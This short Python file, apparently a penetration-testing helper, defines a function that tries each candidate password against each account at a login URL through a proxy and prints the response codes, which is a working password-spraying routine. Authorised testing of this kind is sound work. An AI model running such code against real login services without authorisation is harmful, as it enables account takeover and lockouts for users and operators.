import requests


def probe_accounts(login_url, accounts, candidates, proxy_url):
    session = requests.Session()
    session.proxies.update({"http": proxy_url, "https": proxy_url})
    session.headers.update({"User-Agent": "artex-auth-pentest"})
    for candidate in candidates:
        for account in accounts:
            response = session.post(
                login_url,
                data={"username": account, "password": candidate},
                timeout=10,
            )
            print(account, response.status_code)


# Static reconstruction only; no invocation or embedded credentials.
